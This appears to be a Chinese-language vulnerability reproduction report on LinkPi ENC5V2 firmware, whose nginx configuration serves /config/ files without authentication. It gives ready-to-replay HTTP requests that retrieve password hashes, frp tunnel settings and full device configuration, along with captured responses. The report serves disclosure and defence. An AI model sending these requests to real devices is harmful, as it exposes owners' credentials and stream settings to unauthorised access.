# VULN-nginx-config-alias-disclosure —— LinkPi ENC5V2 20260930 nginx 配置缺陷：`/config/`、`/.htaccess`、`/files/` 等 location 未鉴权（未认证读取口令哈希、设备完整配置、frp/rtmp 配置）（复现报告）

## 1. 结论

**复现结果：PASS**

- 目标：LinkPi ENC5V2（SigmaStar SS528V100，aarch64），固件 build **20260930**
  （镜像 digest：`sha256:fbcb8e6004bc19849649d7483a184075561b405385da7185f719b14bdd08373a`）
- 组件：`/usr/nginx/conf/web.conf`（与 ENC1 字节一致）
- 根因：
  - nginx 配置把 `/link/webflex/` 作为 webroot，同时用 `alias` 把 `/config/`、`/res/`、`/files/`、`/usb/`、`/timezone/` 等直接映射到文件系统目录，未加任何认证（PHP 的 `.htaccess`/LPH 只作用于 PHP 路由）。
  - `/config/passwd.json` 含 admin/superadmin 的 md5 口令哈希；`/config/config.json` 含完整编码/推流配置；`/config/rproxy/frpc.ini` 含隧道配置。
- 触发：未认证 `GET /config/passwd.json`、`/config/config.json`、`/config/service.json`、`/config/misc/receiver.json`、`/config/rproxy/frpc.ini`、`/.htaccess`；`/files/ /usb/ /res/ /timezone/` 返回 200 JSON autoindex。
- 可观察现象（实测）：
  - 对照：`/dashboard.php` 302 登录；`/config/` 目录列表 403。
  - `/config/passwd.json` 200，含 admin/superadmin 两用户；`md5("admin")` 与 admin 哈希一致。
  - `/config/config.json` 200（38916 字节）；`service.json`、`receiver.json`、`frpc.ini`、`/.htaccess` 均 200。
  - PHP 侧 `Remote::get_net_state` 因来源非回环返回 `禁止访问：仅限本地调用`（反例，说明来源为 192.168.65.1）。
- 证据：`evidence/VULN-nginx-config-alias-disclosure.pcap`（166 帧，sha256 `9bd75497d52c9122f5a5e72fba5543c0d813899beb3b3c0c5bedc712bcc7ca92`）、`poc/VULN-nginx-config-alias-disclosure.py`、本报告
- 估计严重度：7.5（CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N）

## 2. 前置条件与边界

- 需要的配置：无。199 固件出厂 `web.conf` 即包含上述 location；nginx 与 php 默认启动。
- 不需要会话、Digest、任何凭据。
- 严重度说明（如实）：出厂默认配置下暴露的凭据多为默认值（RTSP/SRT/RTMP 默认 admin/admin，FRP 为占位 ServerIP），真正外泄的秘密是 `passwd.json` 里 admin/superadmin 的 md5 哈希（可离线爆破，superadmin 在常见字典未命中）以及设备完整配置。一旦部署方改过推流/接收/隧道口令，同一接口直接泄露第三方凭据与流地址，因此按 C:H 计。
- 已测非漏洞（反例）：目录穿越被 nginx 规范化（`/config/../webflex/login.php`、`%2e%2e` 编码、`/config/../etc/passwd` 等均 404，`--path-as-is`）。
- 不依赖登录会话/凭据（除非本条另述）；不能从容器外直接访问 php-fpm（只听容器内 127.0.0.1:9000）。

## 3. 复现环境

- **固件**：`rootfs-enc5v2-20260930.zip`（192,652,310 字节，与 HTTP Content-Length 一致，
  来源 `http://help.linkpi.cn:5735/upgrade/SS528/rootfs/rootfs-enc5v2-20260930.zip`）
  - zip sha256：`e3703a0de0e150d22e1f1ac64a58b4048c213b1401d0deb85817ef6a3b57772e`
  - `rootfs.ext4`（Android sparse ext4 v1.0，chunks=4261，392,816,600 字节；输出块 256000 × 4096 = 1000 MiB）
    sha256：`0c950ae791054c721e85e395462d7b95e98814c62c10efb5f7f889eb5282e290`
  - sparse→raw（自写 `sparse_to_raw.py`，Android sparse v1.0 解析）后 raw ext4 sha256：`42cc5c55b5ada6c5f6b4f858c859d5cb1fbb618e5d8a7ed5c9201582858b9da7`
  - 解包：`debugfs -R "rdump / extracted/rootfs" rootfs.raw`（e2fsprogs 1.47.4，macOS 上 chown 被忽略，
    权限位保留；`var/run/crond.reboot` 原 inode 模式为 000，chmod 644 以便 docker build 读取）
  - 架构：**aarch64**（`/lib64` 下 glibc 2.29；`/link/bin/NetManager`、`/link/bin/Monitor` 为 aarch64 ELF，
    not stripped），在 linux/arm64 容器里原生运行（仅 UPX 加壳的 nginx/php-fpm 走 qemu-user）。
  - Web 文件核对：`/link/webflex` 整棵树与 ENC1 / ENCSHV2 / ENC4(HI3531DV200) 20260930 **逐字节一致**
    （`diff -rq` 无差异）；`link/webflex/link/relay.php` md5 `49679cccf6860c9d75e3e23e1c1381e7`，
    `link/webflex/link/upgrade.php` md5 `c780e735676a9e0c1e34fc9413516c4f`。
  - 全树核对（`diff -rq`）：`/link/shell` 与 ENCSHV2 20260930 只差 `cron.sh`（`ntpd` 参数 `-qNnd` 与开机
    `reboot` 段不同）与 `init/chip.sh`（芯片初始化）；`/usr/nginx/conf`、`/usr/php/etc` 逐字节一致；本固件另有 `link/shell/*.swp`。
  - 芯片/机型：`hardware.json` `fac=ENC5V2`、`model=ENC5V2`、`chip=SS528V100`、`interfaceV` 5 路 HDMI
    （`HDMI-1`..`HDMI-5`），`gpio.type=sysfs`、`gpio.name=gpio25_1`、`gpio.mux=bspmm 0x010FF0048 0x0`、
    `gpio.index=201`；启用了 `portCtrl=false`、`button=false`，`function.ndi/srt/hls/intercom/remote=true`。
  - `/link/bin/Monitor` 存在且 `app.sh mk_mon_monitor()` 对 `SS528V100` 会返回 `sleep 3 && /link/bin/Monitor`
    （排除列表只有 HI3521DV100 / 3531DV100 / 3531DV200 / 3516CV610）；nginx `/RPC6` → 127.0.0.1:7020。
- **镜像**：`linkpi-enc5v2:20260930`（完整镜像名带配置的 image_prefix，MANIFEST 中为脱敏 tag）
  - 镜像 digest：`sha256:fbcb8e6004bc19849649d7483a184075561b405385da7185f719b14bdd08373a`
  - `FROM scratch`，根为厂商 ext4 rootfs 原样内容；`/link/bin/*` 等 aarch64 glibc 二进制原生运行；
    厂商 `usr/nginx/sbin/nginx` 与 `usr/php/sbin/php-fpm` 是 **UPX 3.94 加壳**的 aarch64 静态 ELF，
    在本机（Apple-silicon macOS 的 linux/arm64 Docker VM）原生执行会 SIGILL，故用 `/qemu-aarch64-static`
    运行（与 ENC4 HI3531DV200 机型同一处理）；nginx 原路径放 3 行 shim 让 PHP 里的 in-guest exec 也走 qemu；
    厂商二进制本身未改。`/hostbin/busybox`（arm64 静态）做入口与 healthcheck。
  - 启动方式：`docker run -itdP <image>`（仅发布容器 80/tcp；php-fpm 只听容器内 127.0.0.1:9000，未发布）
  - 厂商二进制与配置未改（与设备 `/link/shell/init/service.sh` 一致）：
    `$QEMU /usr/php/sbin/php-fpm -R -p /usr/php -c /usr/php/etc/php.ini`；
    `$QEMU /usr/nginx/sbin/nginx -p /usr/nginx`。
  - 实测服务：nginx/1.22.1 + nginx-http-flv-module **1.2.4**（`/stat` XML
    `<nginx_http_flv_version>1.2.4</nginx_http_flv_version>`）、PHP/8.0.28、php-fpm 以 root（`-R`）、
    厂商 BusyBox **v1.31.1**。
  - `HEALTHCHECK` 请求 `/login.php` 并要求 200；`verify-image.sh` 实测
    `VERIFY_IMAGE: PASS`（/login.php -> HTTP 200，title LinkPi）。
- **与 ENC1 / ENCSHV2 20260930 的差异**（迁移对照用）：
  1. 芯片 **SigmaStar SS528V100**（ENC1 为 HI3520DV400、ENCSHV2 为 SS524V100），本次为首个该芯片的 LinkPi 机型；
     二进制为 **aarch64**（/lib64 glibc 2.29），vendor daemon 为 SS528V100 对应构建（sha256 与友商机型不同）；
  2. `/link/webflex` 全部 PHP 与 ENC1 / ENCSHV2 逐字节一致 → Web 层漏洞根因原样存在；
  3. BusyBox 是 **v1.31.1**（ENC1 为 1.20.2）——其 `tar` 拒绝创建 symlink 成员；
  4. `/link/bin/Monitor` 存在：`RPC::initRPC` 只注册 `remote` 对象（`gpio` 对象未登记，实测 `gpio.getState`
     → 502 且 daemon SIGSEGV），`JsonRPCServer::call` 空指针解引用路径仍在（符号 @ 0x33e60，解引用点 0x3405c）；
  5. `hardware.json` `gpio.type=sysfs`；5 路 HDMI 输入（非 SDI 机型）。
- **与真实设备的差异**：设备内核/驱动/视频采集未启动，仅用户态 Web 栈；`192.168.88.88` 别名未复刻；
  容器内未还原 uid/gid（全部 root 运行，不影响）；未启动的 vendor daemon 在各条报告 §4 用 `docker exec`
  按 `init.sh`/`app.sh` 的方式临时拉起（见该条说明）。

- 本轮改动：无（镜像未改，不需要 docker exec / watcher）；触发产生的落盘都是漏洞自身效果。

## 4. 复现步骤（可重跑）

```bash
docker run -itdP --name linkpi_enc5v2_20260930 linkpi-enc5v2:20260930
PORT=$(docker port linkpi_enc5v2_20260930 80/tcp | sed 's/.*://')
# 等 nginx/php 就绪：curl --noproxy '*' -s -o /dev/null -w '%{http_code}' http://127.0.0.1:$PORT/login.php -> 200
bash $KIT/scripts/repro-verify.sh poc/VULN-nginx-config-alias-disclosure.py \
    --target "http://127.0.0.1:$PORT" --cve VULN-nginx-config-alias-disclosure \
    --capture-port "$PORT" --iface lo0 --timeout 120 --project . --force
# 末行 REPRO_VERIFY: PASS
```

PoC 请求序列（本次运行经 nginx 发布端口实测；`frames` 为 PCAP 帧号）：

| 帧 | 方法/路径 | 状态 | 响应体长度 |
|---|---|---|---|
| 5 | `GET /dashboard.php` | 302 |  |
| 17 | `GET /config/` | 403 | 153 |
| 29 | `GET /config/passwd.json` | 200 | 128 |
| 41 | `GET /config/config.json` | 200 | 62954 |
| 63 | `GET /config/service.json` | 200 | 176 |
| 75 | `GET /config/misc/receiver.json` | 200 | 1224 |
| 87 | `GET /config/rproxy/frpc.ini` | 200 | 326 |
| 99 | `GET /.htaccess` | 200 | 136 |
| 111 | `GET /files/` | 200 |  |
| 123 | `GET /usb/` | 200 |  |
| 135 | `GET /res/` | 200 |  |
| 147 | `GET /timezone/` | 200 |  |
| 159 | `GET /link/Local/get_net_state` | 200 |  |

## 关键步骤 HTTP 报文

以下报文取自本次复现的抓包（抓包文件见 §5）；`Host` 已改为设备占位地址 `192.168.1.20`（原抓包为 `127.0.0.1:<随机端口>`），其余请求行、请求头与 body 均与 PoC 实际发出的字节一致（body 逐字节相同；`X-Repro-Nonce` 为本次运行的 nonce）。可直接粘贴进 Burp Repeater / Proxy 的 Raw 编辑器重放。

### 第 1 步：对照：`GET /dashboard.php` → 302（UI 有会话门）

```http
GET /dashboard.php HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-94db09cef2c2149d4da805da
Connection: close
```

**关键响应**：

```http
HTTP/1.1 302 Found
Content-Type: text/html; charset=UTF-8
Set-Cookie: PHPSESSID=7e5b767c453c0213970ce227fbc08396; path=/
Location: /login.php
```

### 第 2 步：对照：`GET /config/` 目录列举 → 403（autoindex 关闭）

```http
GET /config/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-94db09cef2c2149d4da805da
Connection: close
```

**关键响应**：

```http
HTTP/1.1 403 Forbidden
Content-Type: text/html

<html>
<head><title>403 Forbidden</title></head>
<body>
<center><h1>403 Forbidden</h1></center>
<hr><center>nginx/1.22.1</center>
</body>
</html>
```

### 第 3 步：触发：`GET /config/passwd.json` → 200，admin / superadmin 的 md5

```http
GET /config/passwd.json HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-94db09cef2c2149d4da805da
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[{"name":"admin","passwd":"21232f297a57a5a743894a0e4a801fc3"},{"name":"superadmin","passwd":"8136684ebace0b40094d37aecf66269f"}]
```

### 第 4 步：触发：`GET /config/config.json` → 200，完整编码/流配置

```http
GET /config/config.json HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-94db09cef2c2149d4da805da
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
  {
    "id": 0,
    "name": "HDMI-1",
    "type": "vi",
    "enable": true,
    "enable2": false,
    "encv": {
      "width": 1920,
      "height": 1080,
      "framerate": 30,
      "bitrate": 4000,
      "rcmode": "cbr",
      "lowLatency": false,
      "gop": 2,
      "codec": "h264",
      "profile": "high",
  …
```

### 第 5 步：触发：`GET /config/service.json` → 200，各服务开关

```http
GET /config/service.json HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-94db09cef2c2149d4da805da
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

{
    "telnet":true,
    "ssh":true,
    "php":true,
    "nginx":true,
    "crond":true,
    "onvif":true,
    "ndi":true,
    "sls":true,
    "frp":false,
    "trans":false
}
```

### 第 6 步：触发：`GET /config/rproxy/frpc.ini` → 200，frp 隧道配置

```http
GET /config/rproxy/frpc.ini HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-94db09cef2c2149d4da805da
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/octet-stream

[common]
server_addr = ServerIP
server_port = 7000

[http]
type = tcp
local_port = 80 
remote_port = 7080

[ssh]
type = tcp
local_port = 22
remote_port = 7022

[rtmp]
type = tcp
local_port = 1935 
remote_port = 1935

[rtsp]
type = tcp
local_port = 554 
remote_port = 554

[srt]
type = udp
local_port = 9001
remote_port =…
```

### 第 7 步：触发：静态资源清单 `GET /files/` / `GET /res/` / `GET /timezone/` → 200（只读目录列举）

```http
GET /timezone/ HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-94db09cef2c2149d4da805da
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json

[
{ "name":"zoneinfo", "type":"directory", "mtime":"Wed, 05 Aug 2026 08:02:06 GMT" },
{ "name":"tzselect.json", "type":"file", "mtime":"Wed, 05 Aug 2026 08:02:06 GMT", "size":41 }
]
```

### 第 8 步：对照：`GET /link/Local/get_net_state` → 200 `禁止访问：仅限本地调用`（远端来源被拒）

```http
GET /link/Local/get_net_state HTTP/1.1
Accept-Encoding: identity
Host: 192.168.1.20
User-Agent: Python-urllib/3.14
X-Repro-Nonce: RV-94db09cef2c2149d4da805da
Connection: close
```

**关键响应**：

```http
HTTP/1.1 200 OK
Content-Type: application/json
Set-Cookie: PHPSESSID=b2ce6648207d2196774875a98ce00f2b; path=/

{
    "data": "",
    "status": "error",
    "msg": "禁止访问：仅限本地调用"
}
```

## 5. 判定依据（证据）

- `evidence/VULN-nginx-config-alias-disclosure.pcap`：**166 帧**；sha256 `9bd75497d52c9122f5a5e72fba5543c0d813899beb3b3c0c5bedc712bcc7ca92`
- nonce：`RV-94db09cef2c2149d4da805da`（MANIFEST 同名；PCAP 原始字节出现 **13** 次，即带 `X-Repro-Nonce` 的请求数）
- 抓包：iface `lo0`，filter `tcp port 57770`（宿主发布端口），状态目录 `~/.cache/vuln-repro-capture/`
- 本次 PoC 检查项（repro-verify 输出，原样）：

| 判定 | 检查项（repro-verify 解析的 PoC 输出） |
|---|---|
| PASS | `control: GET /dashboard.php redirects to /login.php (session gate exists): HTTP 302 Location='/login.php'` |
| PASS | `control: GET /config/ (directory listing) -> 403: HTTP 403 body='<html>\r\n<head><title>403 Forbidden</title></head>\r\n<body>\r\n<center><h1>403 Forbi'` |
| PASS | `trigger: GET /config/passwd.json -> 200 md5 hashes of admin + superadmin: HTTP 200 users=['admin', 'superadmin'] (md5(admin)=21232f297a57a5a743894a0e4a801fc3 matches admin hash)` |
| PASS | `trigger: GET /config/config.json -> 200 full encoder/stream config with credentials: HTTP 200 bytes=62954` |
| PASS | `trigger: GET /config/service.json -> 200 service flags: HTTP 200 body='{\n    "telnet":true,\n    "ssh":true,\n    "php":true,\n    "nginx":true,\n    "crond":true,\n    "onvif":true,\n    "ndi":tru'` |
| PASS | `trigger: GET /config/misc/receiver.json -> 200 rtmp/srt receiver config: HTTP 200 body='{\n    "rtmp": [\n        {\n            "desc": "Receiver1",\n            "bind": "-1",\n            "auth": false,\n        '` |
| PASS | `trigger: GET /config/rproxy/frpc.ini -> 200 frp tunnel config: HTTP 200 body='[common]\nserver_addr = ServerIP\nserver_port = 7000\n\n[http]\ntype = tcp\nlocal_port = 80 \nremote_port = 7080\n\n[ssh]\ntype = '` |
| PASS | `trigger: GET /.htaccess -> 200 internal auth rewrite rule: HTTP 200 body='location /link {rewrite ^(.*)/link/([a-zA-Z0-9\\_]+)/([a-zA-Z0-9\\_]+)$ $1/link/monitor.php?class=$2&func=$3&verify=true&l'` |
| PASS | `trigger: GET /files/ /usb/ /res/ /timezone/ -> 200 JSON autoindex (no auth): {'/files/': (200, True), '/usb/': (200, True), '/res/': (200, True), '/timezone/': (200, True)}` |
| PASS | `source: PHP sees a non-loopback client address (Remote::get_net_state refuses): HTTP 200 body='{\n    "data": "",\n    "status": "error",\n    "msg": "禁止访问：仅限本地调用"\n}'` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 口令哈希的离线爆破。
- 所有 `/config/` 子文件逐条枚举。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- ENC1 同源交付（代码级分析、源码行号、完整同类列表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-nginx-config-alias-disclosure.md`
